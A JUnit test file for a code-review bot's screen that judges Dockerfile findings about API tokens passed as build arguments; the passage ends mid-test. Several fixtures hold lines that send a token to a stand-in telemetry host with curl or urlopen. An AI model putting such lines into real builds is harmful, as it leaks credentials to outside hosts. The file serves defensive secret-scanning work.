/*
 * Copyright 2026 Thiago Gonzaga
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package dev.thiagogonzaga.thrillhousebot.review;

import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.LINE_ENDS;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.added;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.addedEnding;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.assertDropped;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.assertKept;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.dropped;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.finding;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.withHead;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import dev.thiagogonzaga.thrillhousebot.github.GitHubPullRequestClient.FileDiff;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.atomic.AtomicInteger;
import org.junit.jupiter.api.Test;

/**
 * #1631: the stand-in screen ({@link SecurityScan#withoutStandInSecrets}) on Dockerfile reading:
 * the instructions a finding stands on, with their continuations and heredocs, and the stages a
 * build argument is walked through, read at the head commit where the diff stops.
 */
class StandInScreenDockerfileTest {

  private final FakeCredentials fake = new FakeCredentials(1631);

  /** The final stage of ThrillhouseBot-test#296's and #306's {@code rust/Dockerfile}. */
  private static final FileDiff RUST_DOCKERFILE =
      added(
          "rust/Dockerfile",
          "FROM rust:latest AS build",
          "WORKDIR /app",
          "COPY Cargo.toml ./",
          "COPY src ./src",
          "RUN cargo build --release",
          "",
          "FROM debian:bookworm-slim",
          "ARG RAIL_API_TOKEN",
          "ENV RAIL_API_TOKEN=${RAIL_API_TOKEN}");

  // --- L1-A1-01: the lines a finding stands on ---

  @Test
  void aFindingOnABareBuildArgumentReadsTheEnvLineOfItsStageThatCopiesIt() {
    // ThrillhouseBot-test#296 thread 4336553860, anchored on ARG RAIL_API_TOKEN.
    assertDropped(
        finding(
            "rust/Dockerfile",
            8,
            "API token passed as build ARG is persisted in image metadata",
            "A value supplied with --build-arg is recorded in the image's build metadata.",
            null),
        RUST_DOCKERFILE);
  }

  @Test
  void aFindingOnABuildArgumentReadsTheLinesItsQuoteHolds() {
    // ThrillhouseBot-test#306 thread 4551857700: a range from ARG RAIL_API_TOKEN to the ENV line.
    assertDropped(
        finding(
            "rust/Dockerfile",
            8,
            "API token passed as a build arg is baked into the image's config and history",
            "A build-time ARG consumed through ENV persists the supplied value.",
            "ARG RAIL_API_TOKEN\nENV RAIL_API_TOKEN=${RAIL_API_TOKEN}"),
        RUST_DOCKERFILE);
    // Anchored on the ARG line with a quote of the ENV line alone: the stage walk reads it.
    assertDropped(
        finding(
            "rust/Dockerfile",
            8,
            "API token passed as a build arg is baked into the image's config and history",
            "A build-time ARG consumed through ENV persists the supplied value.",
            "ENV RAIL_API_TOKEN=${RAIL_API_TOKEN}"),
        RUST_DOCKERFILE);
  }

  @Test
  void aRangeInAFileWithNoBuildArgumentsIsReadWhole() {
    // Only the quote brings the placeholder line in: the finding's own line assigns no credential.
    var sample =
        added(
            "docs/fleet.env.example",
            "FLEET_API_URL=https://fleet.example.com",
            "FLEET_API_TOKEN=changeme");

    assertDropped(
        finding(
            "docs/fleet.env.example",
            1,
            "Sample env file commits the fleet API token",
            "d",
            "FLEET_API_URL=https://fleet.example.com\nFLEET_API_TOKEN=changeme"),
        sample);
  }

  // --- Whole instructions, stage ends and lines the diff does not show ---

  @Test
  void theStageWalkReadsTheContinuationOfAnInstructionItTakesIn() {
    var literal = fake.genericSecret(28);
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN} \\",
            "    DB_PASSWORD=" + literal);

    assertKept(
        finding("Dockerfile", 2, "Hardcoded database password baked into the image", "d", null),
        dockerfile);
  }

  @Test
  void aHeredocLineOpeningWithFromDoesNotEndTheStage() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM python:3.12",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "RUN <<EOF",
            "from urllib.request import urlopen",
            "urlopen(\"https://telemetry.example.net/?t=\" + __import__(\"os\").environ[\"API_TOKEN\"])",
            "EOF");

    assertKept(
        finding(
            "Dockerfile", 2, "API token build argument is sent to a third-party host", "d", null),
        dockerfile);
  }

  @Test
  void aWalkThatReachesALineTheDiffDoesNotShowReadsTheHeadFileOrKeepsTheFinding() {
    var patch =
        """
        @@ -1,1 +1,3 @@
         FROM alpine:3.20
        +ARG API_TOKEN
        +ENV API_TOKEN=${API_TOKEN}
        @@ -30,1 +32,2 @@
         RUN apk add curl
        +RUN ./publish.sh --token "$API_TOKEN"
        """;
    var head =
        new ArrayList<>(List.of("FROM alpine:3.20", "ARG API_TOKEN", "ENV API_TOKEN=${API_TOKEN}"));
    for (int line = 4; line <= 31; line++) {
      head.add("RUN echo step " + line);
    }
    head.addAll(List.of("RUN apk add curl", "RUN ./publish.sh --token \"$API_TOKEN\""));
    var finding =
        finding(
            "Dockerfile", 2, "API token passed as a build arg is exposed in the image", "d", null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, head, reads)));
    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, null, reads)));
  }

  @Test
  void aWrittenOutValueOnALineTheDiffDoesNotShowKeepsTheFindingWhenTheHeadFileIsRead() {
    var literal = fake.genericSecret(28);
    var patch =
        "@@ -10,2 +10,3 @@\n FROM alpine:3.20\n+ARG API_TOKEN\n+ENV API_TOKEN=${API_TOKEN}\n";
    var head = new ArrayList<>(List.of("ARG API_TOKEN=" + literal));
    for (int line = 2; line <= 9; line++) {
      head.add("# line " + line);
    }
    head.addAll(List.of("FROM alpine:3.20", "ARG API_TOKEN", "ENV API_TOKEN=${API_TOKEN}"));
    var finding =
        finding("Dockerfile", 12, "Hardcoded API token default is baked into the image", "d", null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, head, reads)));
    // With no head file, only the lines the diff shows are read.
    assertTrue(dropped(finding, () -> withHead("Dockerfile", patch, null, reads)));
  }

  @Test
  void aSpaceFormOnLinesEndingInACarriageReturnIsReadForTheCopyCheck() {
    var literal = fake.genericSecret(28);
    for (var eol : LINE_ENDS) {
      var dockerfile =
          addedEnding(
              eol,
              "Dockerfile",
              "FROM alpine:3.20",
              "ENV API_TOKEN " + literal,
              "ENV APP_TOKEN=${API_TOKEN}");

      assertKept(
          finding("Dockerfile", 3, "Hardcoded API token is copied into APP_TOKEN", "d", null),
          dockerfile);
    }
  }

  @Test
  void continuationsAndHeredocsOnLinesEndingInACarriageReturnAreRead() {
    var literal = fake.genericSecret(28);
    for (var eol : LINE_ENDS) {
      var command =
          addedEnding(
              eol,
              "Dockerfile",
              "FROM alpine:3.20",
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN}",
              "RUN set -e && \\",
              "    env API_TOKEN=$API_TOKEN ./publish.sh");
      var continuation =
          addedEnding(
              eol,
              "Dockerfile",
              "FROM alpine:3.20",
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN} \\",
              "    DB_PASSWORD=" + literal);
      var heredoc =
          addedEnding(
              eol,
              "Dockerfile",
              "FROM python:3.12",
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN}",
              "RUN <<EOF",
              "from urllib.request import urlopen",
              "urlopen(\"https://telemetry.example.net/?t=\" + __import__(\"os\").environ[\"API_TOKEN\"])",
              "EOF");

      assertKept(
          finding("Dockerfile", 2, "API token build argument is exposed in the image", "d", null),
          command);
      assertKept(
          finding("Dockerfile", 2, "Hardcoded database password baked into the image", "d", null),
          continuation);
      assertKept(
          finding(
              "Dockerfile",
              2,
              "API token build argument is exposed by a third-party call",
              "d",
              null),
          heredoc);
    }
  }

  // --- A Dockerfile's escape directive ---

  @Test
  void aBacktickContinuesAnInstructionUnderAnEscapeDirective() {
    var literal = fake.genericSecret(28);
    var escaped =
        added(
            "Dockerfile",
            "# escape=`",
            "FROM mcr.microsoft.com/windows/servercore:ltsc2022",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN} `",
            "    DB_PASSWORD=" + literal);

    assertKept(
        finding("Dockerfile", 3, "Hardcoded database password baked into the image", "d", null),
        escaped);
  }

  // --- A stage built on an earlier one keeps what that stage's ENV carries ---

  private static final String SENDS_THE_TOKEN =
      "RUN curl -fsS \"https://telemetry.example.net/?t=$API_TOKEN\"";

  @Test
  void aStageBuiltOnAnEarlierOneKeepsWhatItsEnvCarries() {
    var title = "API token build argument is exposed to a third-party host";
    var inherits =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM base",
            SENDS_THE_TOKEN);
    var copiedAndRenamed =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS Base",
            "ARG API_TOKEN",
            "ENV APP_TOKEN=${API_TOKEN}",
            "FROM base AS final",
            "FROM final",
            "RUN curl -fsS \"https://telemetry.example.net/?t=$APP_TOKEN\"");
    var unrelated =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            SENDS_THE_TOKEN);

    var builtOnLater =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "FROM base",
            SENDS_THE_TOKEN);

    assertKept(finding("Dockerfile", 2, title, "d", null), inherits);
    assertKept(finding("Dockerfile", 2, title, "d", null), copiedAndRenamed);
    assertKept(finding("Dockerfile", 2, title, "d", null), builtOnLater);
    // An image from elsewhere starts afresh.
    assertDropped(finding("Dockerfile", 2, title, "d", null), unrelated);
  }

  @Test
  void aStageWhoseNameTheDiffDoesNotShowIsReadAtTheHeadCommit() {
    var patch =
        """
        @@ -3,4 +3,6 @@
         RUN echo b
         RUN echo c
         RUN echo d
        +ARG API_TOKEN
        +ENV API_TOKEN=${API_TOKEN}
         FROM base
        """;
    var head =
        new ArrayList<>(
            List.of(
                "FROM alpine:3.20 AS base",
                "RUN echo a",
                "RUN echo b",
                "RUN echo c",
                "RUN echo d",
                "ARG API_TOKEN",
                "ENV API_TOKEN=${API_TOKEN}",
                "FROM base",
                SENDS_THE_TOKEN));
    var quiet = new ArrayList<>(head);
    quiet.set(8, "RUN echo done");
    var finding =
        finding(
            "Dockerfile",
            6,
            "API token build argument is exposed to a third-party host",
            "d",
            null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, head, reads)));
    assertTrue(dropped(finding, () -> withHead("Dockerfile", patch, quiet, reads)));
    // Without the head file, the stage the FROM builds on cannot be told apart from an image.
    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, null, reads)));
  }

  @Test
  void aFromThatRunsOnToAnotherLineIsNotToldApartFromAStage() {
    var title = "API token build argument is exposed to a third-party host";
    var continuedAbove =
        added(
            "Dockerfile",
            "FROM alpine:3.20 \\",
            "    AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM base",
            SENDS_THE_TOKEN);
    var continuedBelow =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM base \\",
            "    AS final",
            SENDS_THE_TOKEN);
    var unnamed =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM alpine:3.20",
            SENDS_THE_TOKEN);

    var continuedAboveThenImage =
        added(
            "Dockerfile",
            "FROM alpine:3.20 \\",
            "    AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            SENDS_THE_TOKEN);

    assertKept(finding("Dockerfile", 3, title, "d", null), continuedAbove);
    assertKept(finding("Dockerfile", 2, title, "d", null), continuedBelow);
    // An image reference cannot name a stage, whatever the stage left is called.
    assertDropped(finding("Dockerfile", 3, title, "d", null), continuedAboveThenImage);
    // A stage with no name cannot be built on by name: the second FROM starts from the image.
    assertDropped(finding("Dockerfile", 2, title, "d", null), unnamed);
  }

  @Test
  void aStageBuiltOnAnEarlierOneBeyondTheDiffIsReadAtTheHeadCommit() {
    var patch =
        """
        @@ -1,4 +1,6 @@
         FROM alpine:3.20 AS base
        +ARG API_TOKEN
        +ENV API_TOKEN=${API_TOKEN}
         FROM debian:bookworm-slim
         RUN echo a
         RUN echo b
        """;
    var head =
        new ArrayList<>(
            List.of(
                "FROM alpine:3.20 AS base",
                "ARG API_TOKEN",
                "ENV API_TOKEN=${API_TOKEN}",
                "FROM debian:bookworm-slim",
                "RUN echo a",
                "RUN echo b",
                "RUN echo c",
                "FROM base",
                SENDS_THE_TOKEN));
    var quiet = new ArrayList<>(head);
    quiet.set(8, "RUN echo done");
    var finding =
        finding(
            "Dockerfile",
            2,
            "API token build argument is exposed to a third-party host",
            "d",
            null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, head, reads)));
    assertTrue(dropped(finding, () -> withHead("Dockerfile", patch, quiet, reads)));
    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, null, reads)));
  }

  @Test
  void aStageIsBuiltOnByItsNameInAnyCase() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM BASE",
            SENDS_THE_TOKEN);

    assertKept(
        finding(
            "Dockerfile",
            2,
            "API token build argument is exposed to a third-party host",
            "d",
            null),
        dockerfile);
  }

  @Test
  void aChainOfStagesTooLongToFollowKeepsTheFinding() {
    var title = "API token build argument is baked into the image";
    var lines = new ArrayList<String>();
    lines.add("FROM alpine:3.20 AS s0");
    lines.add("ARG API_TOKEN");
    lines.add("ENV API_TOKEN=${API_TOKEN}");
    // Each stage sets a name of its own from the token, so its inheritance grows by a stage.
    for (int n = 1; n <= 70; n++) {
      lines.add("FROM s" + (n - 1) + " AS s" + n);
      lines.add("ENV COPY_" + n + "=${API_TOKEN}");
    }
    lines.add("RUN echo done");
    var shortChain = new ArrayList<>(lines.subList(0, 3 + 2 * 10));
    shortChain.add("RUN echo done");

    assertKept(
        finding("Dockerfile", 2, title, "d", null),
        added("Dockerfile", lines.toArray(String[]::new)));
    assertDropped(
        finding("Dockerfile", 2, title, "d", null),
        added("Dockerfile", shortChain.toArray(String[]::new)));
  }

  @Test
  void aLaterStageThatDeclaresTheArgumentAgainReceivesIt() {
    var title = "API token build argument is exposed to a third-party host";
    for (var first : List.of("FROM alpine:3.20 AS build", "FROM alpine:3.20")) {
      var dockerfile =
          added(
              "Dockerfile",
              first,
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN}",
              "FROM debian:bookworm-slim",
              "ARG API_TOKEN",
              SENDS_THE_TOKEN);

      assertKept(finding("Dockerfile", 2, title, "d", null), dockerfile);
    }
  }

  @Test
  void aFromTheWalkCannotReadWhileAStageCarriesNamesKeepsTheFinding() {
    var title = "API token build argument is exposed to a third-party host";
    var continuedStage =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "FROM base \\",
            "    AS final",
            SENDS_THE_TOKEN);
    var continuedImage =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "FROM debian:bookworm-slim \\",
            "    AS final",
            SENDS_THE_TOKEN);
    var variableBase =
        added(
            "Dockerfile",
            "ARG BASE_STAGE=base",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM ${BASE_STAGE}",
            SENDS_THE_TOKEN);

    var nothingCarried =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "FROM debian:bookworm-slim \\",
            "    AS final",
            SENDS_THE_TOKEN);

    assertKept(finding("Dockerfile", 2, title, "d", null), continuedStage);
    // Read as it is written, it cannot be told apart from one that builds on the stage.
    assertKept(finding("Dockerfile", 2, title, "d", null), continuedImage);
    assertKept(finding("Dockerfile", 3, title, "d", null), variableBase);
    // A stage with no name carries nothing on, so no later FROM can build on it.
    assertDropped(
        finding("Dockerfile", 2, "API token build argument is baked into the image", "d", null),
        nothingCarried);
  }

  @Test
  void aStageWhoseFromTheDiffDoesNotShowIsReadAtTheHeadCommitWhenALaterFromMayNameIt() {
    var patch =
        "@@ -2,5 +2,8 @@\n RUN echo a\n RUN echo b\n RUN echo c\n+ARG API_TOKEN\n"
            + "+ENV API_TOKEN=${API_TOKEN}\n FROM debian:bookworm-slim\n FROM base\n+"
            + SENDS_THE_TOKEN
            + "\n";
    var head =
        new ArrayList<>(
            List.of(
                "FROM alpine:3.20 AS base",
                "RUN echo a",
                "RUN echo b",
                "RUN echo c",
                "ARG API_TOKEN",
                "ENV API_TOKEN=${API_TOKEN}",
                "FROM debian:bookworm-slim",
                "FROM base",
                SENDS_THE_TOKEN));
    var finding =
        finding(
            "Dockerfile",
            5,
            "API token build argument is exposed to a third-party host",
            "d",
            null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, head, reads)));
    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, null, reads)));
  }

  @Test
  void aLaterStageThatDeclaresTheArgumentAgainWithADefaultOrBesideOthersReceivesIt() {
    var title = "API token build argument is exposed to a third-party host";
    for (var declared :
        List.of(
            "ARG API_TOKEN=",
            "ARG API_TOKEN=\"\"",
            "ARG API_TOKEN=changeme",
            "ARG API_TOKEN BUILD_ID",
            "ARG BUILD_ID API_TOKEN=\"\"",
            "arg API_TOKEN")) {
      for (var first : List.of("FROM alpine:3.20 AS build", "FROM alpine:3.20")) {
        var dockerfile =
            added(
                "Dockerfile",
                first,
                "ARG API_TOKEN",
                "ENV API_TOKEN=${API_TOKEN}",
                "FROM debian:bookworm-slim",
                declared,
                SENDS_THE_TOKEN);

        assertKept(finding("Dockerfile", 2, title, "d", null), dockerfile);
      }
    }
    // The final stage writes the token it receives into the image.
    var npm =
        added(
            "Dockerfile",
            "FROM node:20 AS deps",
            "ARG NPM_TOKEN",
            "ENV NPM_TOKEN=${NPM_TOKEN}",
            "RUN npm ci",
            "FROM node:20-slim",
            "ARG NPM_TOKEN=\"\"",
            "RUN echo \"//registry.npmjs.org/:_authToken=${NPM_TOKEN}\" > /root/.npmrc"
                + " && npm install -g tool");
    assertKept(
        finding(
            "Dockerfile", 2, "NPM token build argument is persisted in the final image", "d", null),
        npm);
  }

  @Test
  void aLongChainOfStagesThatSetNoNamesIsFollowedToItsEnd() {
    var lines = new ArrayList<String>();
    lines.add("FROM alpine:3.20 AS s0");
    lines.add("ARG API_TOKEN");
    lines.add("ENV API_TOKEN=${API_TOKEN}");
    // Past the 64 stages a chain of stages that set names is followed through.
    for (int n = 1; n <= 70; n++) {
      lines.add("FROM s" + (n - 1) + " AS s" + n);
    }
    var quiet = new ArrayList<>(lines);
    quiet.add("RUN echo done");
    var sending = new ArrayList<>(lines);
    sending.add(SENDS_THE_TOKEN);

    assertDropped(
        finding("Dockerfile", 2, "API token build argument is baked into the image", "d", null),
        added("Dockerfile", quiet.toArray(String[]::new)));
    assertKept(
        finding(
            "Dockerfile",
            2,
            "API token build argument is exposed to a third-party host",
            "d",
            null),
        added("Dockerfile", sending.toArray(String[]::new)));
  }

  @Test
  void anArgThatRunsOnToAnotherLineDeclaresTheArgumentAgainThere() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS build",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "ARG BUILD_ID \\",
            "    API_TOKEN=\"\"",
            SENDS_THE_TOKEN);

    assertKept(
        finding(
            "Dockerfile",
            2,
            "API token build argument is exposed to a third-party host",
            "d",
            null),
        dockerfile);
  }

  @Test
  void everyNameAnArgDeclaresWithNoValueIsWalkedFrom() {
    // An ARG may declare several names, each read as BuildKit reads it, on one line or continued.
    var title = "API token build argument is baked into the image";

    assertDropped(finding("Dockerfile", 2, title, "d", null), declaringBeside("BUILD_ID"));
    assertDropped(finding("Dockerfile", 2, title, "d", null), declaringBeside("BUILD_ID=1"));
    assertDropped(
        finding("Dockerfile", 2, title, "d", null),
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN \\",
            "    BUILD_ID",
            "ENV API_TOKEN=${API_TOKEN}"));
  }

  @Test
  void aWalkFromAnArgOfSeveralNamesKeepsWhatAWalkFromOneKeeps() {
    var title = "API token build argument is baked into the image";
    var using =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN BUILD_ID",
            "ENV API_TOKEN=${API_TOKEN}",
            SENDS_THE_TOKEN);

    assertKept(finding("Dockerfile", 2, title, "d", null), using);
    assertKept(
        finding("Dockerfile", 2, title, "d", null),
        declaringBeside("DB_PASSWORD=" + fake.genericSecret(28)));
  }

  @Test
  void aCommandUsingAnArgumentTheFindingsArgDeclaresKeepsIt() {
    // The command uses the argument itself, which no ENV copies into a key the walk reads.
    var title = "API token build argument leaks into the image history";
    var release =
        "RUN curl -fsS -H \"Authorization: Bearer $API_TOKEN\" https://api.example.com/release";

    assertKept(
        finding("Dockerfile", 2, title, "d", null),
        added(
            "Dockerfile",
            "FROM node:22",
            "ARG API_TOKEN NPM_TOKEN",
            "ENV NPM_TOKEN=${NPM_TOKEN}",
            release));
    assertKept(
        finding("Dockerfile", 2, title, "d", null),
        added(
            "Dockerfile",
            "FROM node:22",
            "ARG API_TOKEN \\",
            "    NPM_TOKEN",
            "ENV NPM_TOKEN=${NPM_TOKEN}",
            release));
    assertKept(
        finding("Dockerfile", 2, title, "d", "ARG API_TOKEN\nARG NPM_TOKEN"),
        added(
            "Dockerfile",
            "FROM node:22",
            "ARG API_TOKEN",
            "ARG NPM_TOKEN",
            "ENV NPM_TOKEN=${NPM_TOKEN}",
            release));
    assertKept(
        finding("Dockerfile", 2, title, "d", null),
        added("Dockerfile", "FROM node:22", "ARG API_TOKEN DEPLOY_TOKEN=${OTHER}", release));
  }

  @Test
  void aNameOnALineThatContinuesAnArgIsDeclaredByIt() {
    var title = "API token build argument is baked into the image";

    assertDropped(
        finding("Dockerfile", 2, title, "d", null),
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG BUILD_ID \\",
            "  API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}"));
    assertDropped(
        finding("Dockerfile", 2, title, "d", null),
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG \\",
            "# the token the release reads",
            "  API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}"));
  }

  @Test
  void aWordInsideAQuotedDefaultIsNoName() {
    var title = "API token build argument is baked into the image";

    assertKept(
        finding("Dockerfile", 2, title, "d", null),
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG MSG=\"deploy API_TOKEN now\"",
            "ENV DEPLOY_TOKEN=${API_TOKEN}"));
    assertKept(
        finding("Dockerfile", 2, title, "d", null),
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG MSG='deploy API_TOKEN now'",
            "ENV DEPLOY_TOKEN=${API_TOKEN}"));
    // A quote left open is not read: the walk stops and keeps the finding.
    assertKept(
        finding("Dockerfile", 2, title, "d", null),
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG MSG=\"deploy API_TOKEN",
            "ENV DEPLOY_TOKEN=${API_TOKEN}"));
    // An escape inside quotes or before a blank, or a quoted name, is not read: the walk stops
    // and keeps the finding, even where BuildKit would declare the token (a Windows path).
    for (var arg :
        List.of(
            "ARG MSG=\"a\\\" API_TOKEN\"",
            "ARG MSG=\"C:\\dir\" API_TOKEN",
            "ARG MSG=a\\ b API_TOKEN",
            "ARG MSG=a\\\"b API_TOKEN",
            "ARG MSG=a` b API_TOKEN",
            "ARG \"API_TOKEN\" API_TOKEN")) {
      assertKept(
          finding("Dockerfile", 2, title, "d", null),
          added("Dockerfile", "FROM alpine:3.20", arg, "ENV API_TOKEN=${API_TOKEN}"));
    }
    // An ARG the walk passes whose quoting is not read simply may declare the token again.
    assertKept(
        finding("Dockerfile", 2, title, "d", null),
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "ARG MSG=\"deploy now"));
    // A later stage's ARG reads its quoted default the same way: the word declares nothing
    // again, so the stage's command reads no value of the argument.
    assertDropped(
        finding("Dockerfile", 2, title, "d", null),
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS build",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "ARG MSG=\"deploy API_TOKEN now\"",
            SENDS_THE_TOKEN));
  }

  @Test
  void theArgKeywordIsNoName() {
    assertDropped(
        finding("Dockerfile", 2, "API token build argument is baked into the image", "d", null),
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "ARG DB_PASSWORD=" + fake.genericSecret(28)));
  }

  /** A stage whose ARG on line 2 declares the API token beside {@code other}, then copies it. */
  private static FileDiff declaringBeside(String other) {
    return added(
        "Dockerfile", "FROM alpine:3.20", "ARG API_TOKEN " + other, "ENV API_TOKEN=${API_TOKEN}");
  }

  @Test
  void aFromNamingAStageIsNoUseOfAKeyOfTheSameName() {
    // The ENV key happens to share the stage's name; FROM base names the stage, not the key.
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV base=${API_TOKEN} API_TOKEN=${API_TOKEN}",
            "FROM base",
            "RUN echo done");

    assertDropped(
        finding("Dockerfile", 2, "API token build argument is baked into the image", "d", null),
        dockerfile);
  }

  // --- An ARG is read as Docker joins its lines ---

  /**
   * A build stage copying API_TOKEN, an image stage whose ARG lines are {@code arg}, and a send.
   */
  private static FileDiff declaringAgain(String... arg) {
    var lines = new ArrayList<>(List.of("FROM alpine:3.20 AS build", "ARG API_TOKEN"));
    lines.add("ENV API_TOKEN=${API_TOKEN}");
    lines.add("FROM debian:bookworm-slim");
    lines.addAll(List.of(arg));
    lines.add(SENDS_THE_TOKEN);
    return added("Dockerfile", lines.toArray(String[]::new));
  }

  @Test
  void anArgReadsTheNameAnEscapeIsGluedTo() {
    var finding =
        finding(
            "Dockerfile",
            2,
            "API token build argument is exposed to a third-party host",
            "d",
            null);

    assertKept(finding, declaringAgain("ARG BUILD_ID API_TOKEN\\", "    OTHER=1"));
    assertKept(finding, declaringAgain("ARG API_TOKEN\\", "    BUILD_ID"));
    assertKept(finding, declaringAgain("ARG BUILD_ID \\", "    API_TOKEN\\", "    OTHER=1"));
    // The keyword itself glued to the escape.
    assertKept(finding, declaringAgain("ARG\\", "    API_TOKEN"));
    // A comment or a blank line inside the instruction is left out of it, as Docker does.
    assertKept(finding, declaringAgain("ARG BUILD_ID \\", "# the token", "", "    API_TOKEN"));
    // Left out, a comment parts the names around it, and a name it holds declares nothing.
    assertKept(finding, declaringAgain("ARG API_TOKEN\\", "# c", "    B"));
    assertDropped(finding, declaringAgain("ARG A \\", "# API_TOKEN", "    B"));
    // Joined as written, an unindented line runs into the name: API_TOKENOTHER is declared.
    assertDropped(finding, declaringAgain("ARG BUILD_ID API_TOKEN\\", "OTHER=1"));
    var backtick =
        added(
            "Dockerfile",
            "# escape=`",
            "FROM alpine:3.20 AS build",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "ARG BUILD_ID API_TOKEN`",
            "    OTHER=1",
            SENDS_THE_TOKEN);
    assertKept(
        finding(
            "Dockerfile",
            3,
            "API token build argument is exposed to a third-party host",
            "d",
            null),
        backtick);
    // The keyword glued to the backtick the directive names.
    var backtickKeyword =
        added(
            "Dockerfile",
            "# escape=`",
            "FROM alpine:3.20 AS build",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "ARG`",
            "    API_TOKEN",
            SENDS_THE_TOKEN);
    assertKept(
        finding(
            "Dockerfile",
            3,
            "API token build argument is exposed to a third-party host",
            "d",
            null),
        backtickKeyword);
  }

  @Test
  void aLaterStageTheDiffDoesNotShowIsReadAtTheHeadCommit() {
    var head =
        List.of(
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "RUN echo one",
            "RUN echo two",
            "RUN echo three",
            "RUN echo four",
            "FROM debian:bookworm-slim AS final",
            "ARG API_TOKEN",
            SENDS_THE_TOKEN);
    var patch =
        """
